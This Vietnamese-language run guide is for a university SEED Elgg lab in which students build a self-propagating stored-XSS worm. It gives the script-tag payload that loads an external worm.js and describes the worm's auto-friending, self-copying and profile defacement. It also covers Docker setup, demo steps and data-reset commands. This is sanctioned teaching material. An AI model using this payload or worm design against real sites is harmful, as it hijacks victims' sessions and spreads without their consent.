# HƯỚNG DẪN CHẠY TOÀN BỘ DỰ ÁN — LAB XSS WORM (NHÓM 6)

> Đề tài 06. XSS — An toàn máy tính (CompSec K68A4, HUS)
> Môi trường: lab SEED Elgg trên Docker. **Cấm dùng ngoài lab.**
> Đây là file hướng dẫn chạy duy nhất — làm theo đúng thứ tự từ trên xuống.

---

## TỔNG QUAN DỰ ÁN

**Mục tiêu:** khai thác lỗ hổng Stored XSS trong trường *Brief Description* của Elgg để
tạo worm **tự lan truyền**:

1. Nạn nhân mở hồ sơ chứa payload → trình duyệt nạn nhân tự tải `worm.js` từ web server bên ngoài
2. Worm thực hiện 3 hành động dưới phiên của nạn nhân:
   - (a) **Tự kết bạn** với tài khoản tấn công (samy, GUID 59)
   - (b) **Chép payload vào Brief Description của nạn nhân** → hồ sơ nạn nhân thành điểm phát tán mới → **tự lan truyền**
   - (c) **Đổi About me** thành *"Tài khoản này đã bị Hack bởi 23001913"*

**Cơ chế bypass giới hạn 250 ký tự (Link approach):** payload chỉ 53 ký tự —
mỗi `<script src="http://localhost:8000/worm.js"></script>` — mã thật nằm ở file ngoài.

**Sơ đồ tổng thể:**
```
[Windows host]
 ├─ Docker Desktop → container elgg-10.9.0.5 (Elgg, cổng 80) ← http://www.seed-server.com
 │                   container mysql-10.9.0.6 (MySQL, DB elgg_seed)
 ├─ python -m http.server 8000  (thư mục serve\) → phục vụ worm.js cho trình duyệt nạn nhân
 └─ python exploit.py           → cài payload vào profile samy
```

**Bảng tài khoản:**
| Tài khoản | Mật khẩu | GUID | Vai trò |
|---|---|---|---|
| samy | seedsamy | **59** | TÀI KHOẢN TẤN CÔNG |
| alice | seedalice | 56 | Nạn nhân 1 |
| boby | seedboby | 57 | Nạn nhân 2 (chứng minh tự lan truyền) |
| charlie | seedcharlie | 58 | Nạn nhân dự phòng |
| admin | seedelgg | 49 | Quản trị |

---

## BƯỚC 1. CHUẨN BỊ MÔI TRƯỜNG (làm 1 lần, trước buổi demo)

### 1.1. Cài đặt cần có
- Docker Desktop (Windows) — chạy và **để cửa sổ ở trạng thái minimize, TUYỆT ĐỐI KHÔNG ĐÓNG** (đóng cửa sổ = tắt engine)
- Python 3 + thư viện `requests`:
  ```powershell
  python --version
  python -c "import requests; print('OK')"
  ```

### 1.2. Trỏ tên miền về máy (PowerShell **Run as Administrator**)
Mở `notepad C:\Windows\System32\drivers\etc\hosts` và đảm bảo có dòng:
```
127.0.0.1  www.seed-server.com
```

### 1.3. Kiểm tra docker-compose.yml
File `D:\Atmt\Labsetup\docker-compose.yml`, service elgg phải có:
```yaml
    ports:
      - "80:80"
```
(Không có thì Windows không truy cập được Elgg.)

### 1.4. Khởi động các container
```powershell
cd D:\Atmt\Labsetup
docker compose up -d --build
```
Đợi 30–60 giây cho MySQL nạp dữ liệu từ `elgg.sql`.

**Kiểm tra:** mở `http://www.seed-server.com` → thấy trang **"Elgg For SEED Labs"**.
Nếu chưa lên, đợi thêm 30s rồi bấm F5 (MySQL cần thời gian nạp lần đầu).

---

## BƯỚC 2. KHỞI ĐỘNG WEB SERVER CHỨA WORM (terminal thứ 2 — GIỮ MỞ suốt demo)

> 🔒 **Chỉ phục vụ đúng file `worm.js`**, không phục vụ cả thư mục `attacks\`.
> Nếu chạy `python -m http.server` ngay trong `attacks\`, bất kỳ ai vào được cổng 8000
> đều đọc được `exploit.py`, `HUONG_DAN.md`, MSSV… → lộ toàn bộ mã nguồn.

### 2.1. Tạo thư mục phục vụ riêng (làm 1 lần — và mỗi khi sửa `worm.js`)
```powershell
cd D:\Atmt\Labsetup
New-Item -ItemType Directory .\serve -Force | Out-Null
Copy-Item .\attacks\worm.js .\serve\worm.js -Force
```

### 2.2. Chạy server
```powershell
cd D:\Atmt\Labsetup\serve
python -m http.server 8000 --bind 127.0.0.1
```

- `--bind 127.0.0.1` → chỉ máy này truy cập được, không lộ ra mạng LAN
- Thư mục `serve\` chỉ có `worm.js` → không lộ source code

**Kiểm tra:** mở `http://localhost:8000/worm.js` → thấy mã JavaScript → HTTP 200.
Mở `http://localhost:8000/` → chỉ thấy duy nhất `worm.js`.

> ⚠️ Nếu `worm.js` không tải được khi dùng `--bind 127.0.0.1` (Chrome ưu tiên IPv6 `::1`):
> bỏ `--bind 127.0.0.1`, hoặc đổi payload sang `http://127.0.0.1:8000/worm.js` (56 ký tự, vẫn < 250).

> 💡 Mỗi lần sửa `attacks\worm.js` phải chạy lại lệnh 2.1 để copy sang `serve\`,
> nếu không server vẫn phục vụ bản cũ.

Cửa sổ này phải mở liên tục — nếu tắt thì trình duyệt nạn nhân không tải được worm.

---

## BƯỚC 3. CÀI MỒI TẤN CÔNG VÀO PROFILE samy (terminal thứ 3)

```powershell
cd D:\Atmt\Labsetup\attack
python exploit.py
```

Kết quả đúng:
```
[+] Đã đăng nhập với tư tài khoản tấn công: samy
[+] GUID của tài khoản tấn công: 59
[+] Đã gửi yêu cầu sửa hồ sơ (HTTP 200)
[=] Độ dài payload: 53 / 250 ký tự
[=] Brief Description chứa payload : CÓ
[=] About me chứa thông báo hack   : CHƯA (samy không tự đổi About của mình)
[+] NHIỆM VỤ HOÀN TẤT — bây giờ mở profile samy bằng tài khoản khác (alice)
```
> Dòng cuối chỉ in khi **Brief Description đã chứa payload**. Còn `About me: CHƯA` là **đúng**:
> worm chỉ đổi About me của **nạn nhân**, không đổi của samy.

**Thao tác tay thay thế** (đẹp hơn khi quay video):
đăng nhập `samy / seedsamy` → **Edit profile** → dán payload vào ô **Brief Description** → **Save**.

**Kiểm tra sâu bằng DB (tùy chọn):**
```powershell
docker exec mysql-10.9.0.6 mysql -useed -pdees elgg_seed -e "SELECT id,entity_guid,name,LEFT(value,60) AS v FROM elgg_annotations WHERE name LIKE 'profile:%';"
```
→ Phải thấy đúng 1 dòng `profile:briefdescription` cho entity 59.

> 💡 Nếu đã từng sửa DB trực tiếp bằng SQL mà trang web hiển thị dữ liệu cũ:
> `docker exec elgg-10.9.0.5 bash -c "rm -rf /var/elgg-data/caches/stash"` rồi `docker restart elgg-10.9.0.5`

---

## BƯỚC 4. DEMO / QUAY VIDEO — LUỒNG TẤN CÔNG 4 CẢNH

> Tất cả thao tác trong trình duyệt tại `http://www.seed-server.com` (www là bắt buộc).
> Trước mỗi lần chụp nhớ **Ctrl + F5** (hard refresh) để tránh trang cache cũ.
> Chụp màn hình: `Win + Shift + S` → dán vào PowerPoint bằng `Ctrl + V`.

### CẢNH 1 — Mốc TRƯỚC (bằng chứng sạch)
1. Đăng nhập `alice / seedalice`
2. Vào **Members → Samy** (hoặc gõ `www.seed-server.com/profile/samy`)
3. **Ctrl + F5** → chụp màn hình khung thông tin của samy:
   - Brief description: trông trống (payload là thẻ script, không hiện chữ)
   - Nút **Add friend** còn hiện (alice chưa kết bạn với samy)
4. Chụp thêm trang Friends của alice (bấm avatar alice → More → Friends): **trống**
5. Bằng chứng Stored XSS (rất đẹp cho slide): bấm **Ctrl + U** (view source)
   → Ctrl+F gõ `worm.js` → thấy nguyên vẹn
   `<script src="http://localhost:8000/worm.js"></script>` trong HTML → chụp

### CẢNH 2 — KÍCH HOẠT (trình duyệt nạn nhân tự tải worm)
1. Mở **F12** → tab **Network** → tích ô **Disable cache**
2. **Ctrl + F5** lại trang profile samy
3. Trong danh sách Network tìm dòng `worm.js` → **Status 200** → chụp
   → Giải thích: trình duyệt alice tự lấy mã worm từ web server BÊN NGOÀI (Link approach)

### CẢNH 3 — Mốc SAU (tác hại trên alice)
Chờ 2–3 giây (worm chờ elgg nạp rồi mới hành động), sau đó **F5**:
1. Xem hồ sơ **alice** (bấm avatar): mục **About me** =
   *"Tài khoản này đã bị Hack bởi 23001913"* → chụp
2. **More → Friends** của alice: có **Samy** (tự kết bạn ngoài ý muốn) → chụp
3. Mở lại trang profile alice với F12 → Network: thấy `worm.js` tải lần nữa
   → profile alice giờ là **điểm phát tán mới** → chụp

### CẢNH 4 — TỰ LAN TRUYỀN (mắt xích thứ 2)
1. **Đăng xuất** alice → đăng nhập `boby / seedboby`
2. Mở **profile của ALICE** (`www.seed-server.com/profile/alice`) — KHÔNG mở profile samy!
3. Đợi 2–3 giây → **F5 hai lần**
4. Xem hồ sơ **boby**: About me bị đổi + kết bạn samy + Brief description chứa payload → chụp
5. Chốt bằng dữ liệu thô:
   ```powershell
   docker exec mysql-10.9.0.6 mysql -useed -pdees elgg_seed -e "SELECT entity_guid,name,LEFT(value,55) AS v,access_id FROM elgg_annotations WHERE name LIKE 'profile:%' ORDER BY entity_guid,id; SELECT guid_one,relationship,guid_two FROM elgg_entity_relationships WHERE relationship='friend';"
   ```
   → `profile:description` = "Hack bởi..." cho **cả 56 (alice) lẫn 57 (boby)**
   + quan hệ `friend` từ alice và boby → 59 (samy)

---

## BƯỚC 5. KHÔI PHỤC MÔI TRƯỜNG SAU DEMO

### 5.1. Về trạng thái sạch hoàn toàn (làm lại từ đầu)

> ⚠️ **`docker compose down -v` KHÔNG xoá dữ liệu của lab này.**
> `-v` chỉ xoá *named volume* (volume do Docker quản lý). MySQL ở đây dùng **bind mount**
> `./mysql_data:/var/lib/mysql` — tức một thư mục thật trên Windows — nên `-v` không làm gì cả.
> Nếu không xoá thư mục đó, MySQL sẽ khởi động lại trên **datadir cũ** (vẫn còn payload,
> "Hack bởi", quan hệ bạn bè) và **không** nạp lại `elgg.sql`.

```powershell
cd D:\Atmt\Labsetup

# 1) Tắt container TRƯỚC khi xoá (nếu không, ibdata1/binlog bị khoá → xoá thất bại)
docker compose down
Start-Sleep -Seconds 3

# 2) Xoá datadir + KIỂM CHỨNG ngay (đừng bỏ qua bước Test-Path)
Remove-Item .\mysql_data -Recurse -Force -ErrorAction Stop
if (Test-Path .\mysql_data) { throw "XOÁ THẤT BẠI: file đang bị khoá!" }

# 3) Dựng lại — MySQL thấy datadir trống nên tự import elgg.sql
docker compose up -d --build

# 4) Đợi 30-60s rồi kiểm tra DB đã sạch
docker exec mysql-10.9.0.6 mysql -useed -pdees elgg_seed -N -e "SELECT COUNT(*) FROM elgg_annotations WHERE name LIKE 'profile:%';"
```

Kết quả đúng: lệnh (4) trả về **`0`** → không còn payload, không còn "Hack bởi".
Sau đó chạy lại **Bước 2** (server 8000) và **Bước 3** (`python exploit.py`).

**Nếu `Remove-Item` vẫn báo "being used by another process":**
```powershell
cd D:\Atmt\Labsetup
docker compose down
Start-Sleep -Seconds 5
cmd /c rd /s /q D:\Atmt\Labsetup\mysql_data
Test-Path D:\Atmt\Labsetup\mysql_data   # phải là False
docker compose up -d
```

**Cách nhận biết mình đã quên xoá dữ liệu** (container mới nhưng dữ liệu cũ):
```powershell
Get-Item D:\Atmt\Labsetup\mysql_data | Select-Object CreationTime
```
Nếu `CreationTime` vẫn là ngày cũ (không phải vừa tạo lại) thì datadir **chưa** bị xoá —
dù `docker compose ps` báo container "Created ... seconds ago".

### 5.2. Chỉ sửa lại hồ sơ nạn nhân về giá trị chuẩn (giữ môi trường)
```powershell
cd D:\Atmt\Labsetup\attack
python fix_alice.py
```
(Hoặc đăng nhập alice → Edit profile → sửa 2 trường → Save.)

### 5.3. File công cụ phụ (không cần nộp, có thể xóa sau demo)
`attacks\fix_alice.py` — chỉ dùng khi cần sửa hồ sơ alice về trạng thái chuẩn.

---

## XỬ LÝ SỰ CỐ THƯỜNG GẶP

| Hiện tượng | Nguyên nhân | Cách xử lý |
|---|---|---|
| `HTTP 000` / không vào được site | Docker Desktop đã tắt, hoặc hosts/cổng 80 thiếu | Mở lại Docker Desktop (chỉ minimize); kiểm tra `docker ps`, hosts file, `ports: - "80:80"` |
| `elgg.js` trả **500** → worm không chạy | File `ajax.js` (và `script_area4/5/6.js`) tải từ Google Drive là **trang HTML cảnh báo quét virus**, không phải JS thật → build vào image làm gãy JSMin | Lấy file thật từ image gốc rồi build lại (xem mục C1 bên dưới) |
| worm.js tải 200 nhưng **không có hiệu ứng** | Payload nằm **giữa trang**, còn `elgg.js` (định nghĩa `elgg.session`) nằm **cuối trang** → worm chạy trước khi `elgg` tồn tại | Đã có cơ chế chờ trong worm.js (poll 50ms, tối đa 10s). Đợi 2–3s rồi F5; đảm bảo server 8000 còn mở |
| **About me có nhãn nhưng không có chữ** | Trang `/members` hiển thị payload **2 lần** → worm chạy song song 2 POST đua nhau → tạo bản ghi trùng trong `elgg_annotations` → giá trị thành mảng → Elgg render rỗng | Đã có chốt chặn chạy-1-lần-mỗi-trang trong worm.js. Dọn dữ liệu: `python fix_alice.py` (hoặc tự Edit profile qua giao diện) |
| Trang hiện **dữ liệu cũ** dù DB đã đổi | Nhiều lớp cache của Elgg (stash trong `/var/elgg-data/caches/`, browser cache) | **Ctrl + F5**; xóa stash + restart container (lệnh ở mục C2). Quy tắc vàng: **sửa profile qua HTTP action, không sửa DB trực tiếp** |
| Đã `docker compose down` rồi `up` nhưng **payload/dữ liệu vẫn còn** | (1) dùng `down -v` — chỉ xoá named volume, **không** xoá bind mount `./mysql_data`; (2) xoá khi container còn chạy → file bị khoá, lệnh xoá thất bại; (3) chạy `Remove-Item .\mysql_data` ở sai thư mục; (4) Docker còn giữ handle 1–3s sau `down` | Làm đúng **mục 5.1**: `down` → `Start-Sleep 3` → `Remove-Item ... -ErrorAction Stop` → **`Test-Path` phải False** → `up -d`. Kiểm chứng cuối bằng `SELECT COUNT(*) ... WHERE name LIKE 'profile:%'` = **0** |
| Tab `worm.js` không có trong Network | Payload chưa vào profile; server 8000 tắt; hoặc server đang chạy ở sai thư mục / `serve\worm.js` là bản cũ | Chạy lại `python exploit.py`; chạy server trong `serve\` (Bước 2.2); nếu vừa sửa worm.js thì copy lại (Bước 2.1); kiểm tra `http://localhost:8000/worm.js` trả 200 |
| Build lại vẫn lỗi JS | File ghi bằng redirect PowerShell `>` → **UTF-16** làm hỏng JS | Chỉ dùng `docker cp` để lấy file từ image gốc (xem mục C1) |

### C1. Lấy lại `ajax.js` thật từ image gốc (khi elgg.js trả 500)
```powershell
docker create --name tmp-extract handsonsecurity/seed-elgg:original
docker cp tmp-extract:/var/www/elgg/vendor/elgg/elgg/views/default/core/js/ajax.js D:\Atmt\Labsetup\image_www\elgg\ajax.js
docker rm tmp-extract
cd D:\Atmt\Labsetup
docker compose up -d --build
```
(3 file `script_area4/5/6.js` của lab CSP nếu cần: tải lại bằng URL
`https://drive.usercontent.google.com/download?id=<ID>&export=download&confirm=t`)

### C2. Xóa cache của Elgg (khi trang phục vụ dữ liệu cũ)
```powershell
docker exec elgg-10.9.0.5 bash -c "rm -rf /var/elgg-data/caches/stash"
docker restart elgg-10.9.0.5
```

---

## FILE TRONG DỰ ÁN (`D:\Atmt\Labsetup\attacks\`)

| File | Vai trò |
|---|---|
| `exploit.py` | **File nộp bài**: đăng nhập samy bằng HTTP, cài payload vào Brief Description, tự kiểm chứng |
| `worm.js` | **File nộp bài**: worm tự lan truyền — 3 hành động (a)(b)(c), chờ elgg sẵn sàng, chạy 1 lần/trang |
| `payload.txt` | Payload 53 ký tự (≤ 250) |
| `HUONG_DAN.md` | Chính là file này — hướng dẫn chạy toàn bộ dự án |
| `fix_alice.py` | Công cụ phụ: sửa hồ sơ alice về trạng thái chuẩn (không cần nộp) |

> `D:\Atmt\Labsetup\serve\worm.js` — **bản copy chỉ để phục vụ HTTP** (Bước 2).
> Thư mục `serve\` nằm trong `.gitignore`, không đưa lên GitHub; tạo lại bằng lệnh ở Bước 2.1.

## KHAI BÁO SỬ DỤNG AI (ghi vào slide)
AI hỗ trợ soạn khung `worm.js`/`exploit.py` và gỡ lỗi môi trường (tìm lỗi build, cơ chế cache của Elgg).
Nhóm tự chạy, kiểm chứng toàn bộ trên lab Docker và nắm rõ từng dòng mã.
